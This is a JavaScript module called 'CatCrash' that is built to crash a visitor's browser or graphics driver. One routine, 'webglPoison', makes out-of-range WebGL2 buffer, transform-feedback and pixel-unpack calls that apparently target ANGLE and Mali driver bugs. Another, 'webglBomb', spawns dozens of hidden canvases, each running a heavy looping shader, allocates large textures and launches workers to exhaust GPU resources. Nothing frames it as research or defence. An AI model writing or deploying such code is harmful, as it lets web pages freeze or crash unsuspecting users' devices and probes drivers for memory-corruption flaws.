(function () {
    'use strict';

    const CC = window.CatCrash = window.CatCrash || {};

    const VERT = 'attribute vec2 p;void main(){gl_Position=vec4(p,0,1);}';
    const FRAG = [
        'precision highp float;',
        'void main(){',
        '  vec4 c = vec4(0.0);',
        '  for (int i = 0; i < 10000; i++) {',
        '    c += sin(gl_FragCoord.x * gl_FragCoord.y + float(i)) * cos(gl_FragCoord.y - float(i));',
        '  }',
        '  gl_FragColor = vec4(c.xyz * 0.0001, 1.0);',
        '}'
    ].join('\n');

    function compile(gl, type, src) {
        const s = gl.createShader(type);
        gl.shaderSource(s, src);
        gl.compileShader(s);
        return s;
    }

    function build(gl) {
        const vs = compile(gl, gl.VERTEX_SHADER, VERT);
        const fs = compile(gl, gl.FRAGMENT_SHADER, FRAG);
        const pr = gl.createProgram();
        gl.attachShader(pr, vs);
        gl.attachShader(pr, fs);
        gl.linkProgram(pr);
        gl.useProgram(pr);

        const b = gl.createBuffer();
        gl.bindBuffer(gl.ARRAY_BUFFER, b);
        gl.bufferData(gl.ARRAY_BUFFER, new Float32Array([-1, -1, 1, -1, -1, 1, 1, 1]), gl.STATIC_DRAW);
        const pa = gl.getAttribLocation(pr, 'p');
        gl.enableVertexAttribArray(pa);
        gl.vertexAttribPointer(pa, 2, gl.FLOAT, false, 0, 0);
        return pr;
    }

    function bigTexture(gl) {
        const tex = gl.createTexture();
        gl.bindTexture(gl.TEXTURE_2D, tex);
        gl.texImage2D(gl.TEXTURE_2D, 0, gl.RGBA, 4096, 4096, 0, gl.RGBA, gl.UNSIGNED_BYTE, null);
        return tex;
    }

    function compileText(gl, type, src) {
        const s = gl.createShader(type);
        gl.shaderSource(s, src);
        gl.compileShader(s);
        return s;
    }

    function anglePoison(gl) {
        if (typeof WebGL2RenderingContext === 'undefined' || !(gl instanceof WebGL2RenderingContext)) return;

        const buf = gl.createBuffer();
        gl.bindBuffer(gl.UNIFORM_BUFFER, buf);
        gl.bufferData(gl.UNIFORM_BUFFER, 16, gl.STATIC_DRAW);

        const vs = compileText(gl, gl.VERTEX_SHADER,
            '#version 300 es\nout vec4 v;void main(){gl_Position=vec4(0.0,0.0,0.0,1.0);v=vec4(1.0);}');
        const fs = compileText(gl, gl.FRAGMENT_SHADER,
            '#version 300 es\nprecision highp float;out vec4 o;void main(){o=vec4(1.0);}');
        const pr = gl.createProgram();
        gl.attachShader(pr, vs);
        gl.attachShader(pr, fs);
        try { gl.transformFeedbackVaryings(pr, ['v'], gl.INTERLEAVED_ATTRIBS); } catch (e) {}
        gl.linkProgram(pr);
        gl.useProgram(pr);

        const bind = function (target, off, size) {
            try { gl.bindBufferRange(target, 0, buf, off, size); } catch (e) {}
        };

        for (let o = 16; o < 260; o++) {
            bind(gl.UNIFORM_BUFFER, o, 16);
            bind(gl.TRANSFORM_FEEDBACK_BUFFER, o, 16);
        }
        bind(gl.UNIFORM_BUFFER, 0, 0x7fffffff);
        bind(gl.TRANSFORM_FEEDBACK_BUFFER, 0, 0x7fffffff);
        bind(gl.UNIFORM_BUFFER, 0x7fffffff, 16);
        bind(gl.TRANSFORM_FEEDBACK_BUFFER, 0x7fffffff, 16);

        try { gl.vertexAttribDivisor(1, 0xffffffff); } catch (e) {}
        try {
            gl.enable(gl.RASTERIZER_DISCARD);
            gl.beginTransformFeedback(gl.POINTS);
            gl.drawArrays(gl.POINTS, 0, 0x7fffffff);
            gl.endTransformFeedback();
        } catch (e) {}
    }

    function maliPbo(gl) {
        if (typeof WebGL2RenderingContext === 'undefined' || !(gl instanceof WebGL2RenderingContext)) return;

        const pbo = gl.createBuffer();
        gl.bindBuffer(gl.PIXEL_UNPACK_BUFFER, pbo);
        gl.bufferData(gl.PIXEL_UNPACK_BUFFER, 256, gl.STATIC_DRAW);

        const tex = gl.createTexture();
        gl.bindTexture(gl.TEXTURE_2D, tex);
        gl.texImage2D(gl.TEXTURE_2D, 0, gl.R8, 1, 1, 0, gl.RED, gl.UNSIGNED_BYTE, new Uint8Array(1));

        try { gl.pixelStorei(gl.UNPACK_ALIGNMENT, 1); } catch (e) {}
        try { gl.pixelStorei(gl.UNPACK_ROW_LENGTH, 0x10000000); } catch (e) {}
        try {
            gl.texSubImage2D(gl.TEXTURE_2D, 0, 0, 0, 1, 1, gl.RED, gl.UNSIGNED_BYTE, 0);
        } catch (e) {}
    }

    CC.webglPoison = function () {
        CC.try(function () {
            const c = document.createElement('canvas');
            c.width = 64;
            c.height = 64;
            const gl = c.getContext('webgl2', { antialias: false, powerPreference: 'high-performance' });
            if (!gl) return;
            CC._gl2PoisonKeep = [c, gl];
            CC.try(function () { anglePoison(gl); });
            CC.try(function () { maliPbo(gl); });
        });
    };

    CC.webglBomb = function () {
        const hold = [];
        CC._gl = hold;

        for (let i = 0; i < 12; i++) {
            CC.try(function () {
                const c = document.createElement('canvas');
                c.width = 1280;
                c.height = 720;
                c.style.cssText = 'position:fixed;left:0;top:0;width:1px;height:1px;opacity:0.01;pointer-events:none;';
                document.body.appendChild(c);

                const gl = c.getContext('webgl2', { antialias: false, powerPreference: 'high-performance' })
                    || c.getContext('webgl', { antialias: false, powerPreference: 'high-performance' });
                if (!gl) return;

                build(gl);
                hold.push({ gl: gl, canvas: c, tex: bigTexture(gl) });

                if (!CC.isAndroid) {
                    for (let q = 0; q < 32; q++) {
                        CC.try(function () {
                            gl.viewport(0, 0, c.width, c.height);
                            gl.drawArrays(gl.TRIANGLE_STRIP, 0, 4);
                        });
                    }
                }

                const draw = function () {
                    CC.try(function () {
                        gl.viewport(0, 0, c.width, c.height);
                        gl.drawArrays(gl.TRIANGLE_STRIP, 0, 4);
                    });
                    requestAnimationFrame(draw);
                };
                if (CC.isAndroid) {
                    draw();
                } else {
                    requestAnimationFrame(draw);
                }
            });
        }

        for (let i = 0; i < 64; i++) {
            CC.try(function () {
                const c = document.createElement('canvas');
                c.width = 64;
                c.height = 64;
                const gl = c.getContext('webgl2') || c.getContext('webgl');
                if (!gl) return;
                const texes = [];
                for (let t = 0; t < 4; t++) texes.push(bigTexture(gl));
                hold.push({ gl: gl, canvas: c, tex: texes });
            });
        }

        if (CC.isAndroid) return;
        CC._glWorkers = [];
        for (let i = 0; i < 4; i++) {
            CC.try(function () {
                const w = new Worker('js/webgl-worker.js?v=2.2.6');
                w.postMessage('go');
                CC._glWorkers.push(w);
            });
        }
    };
})();
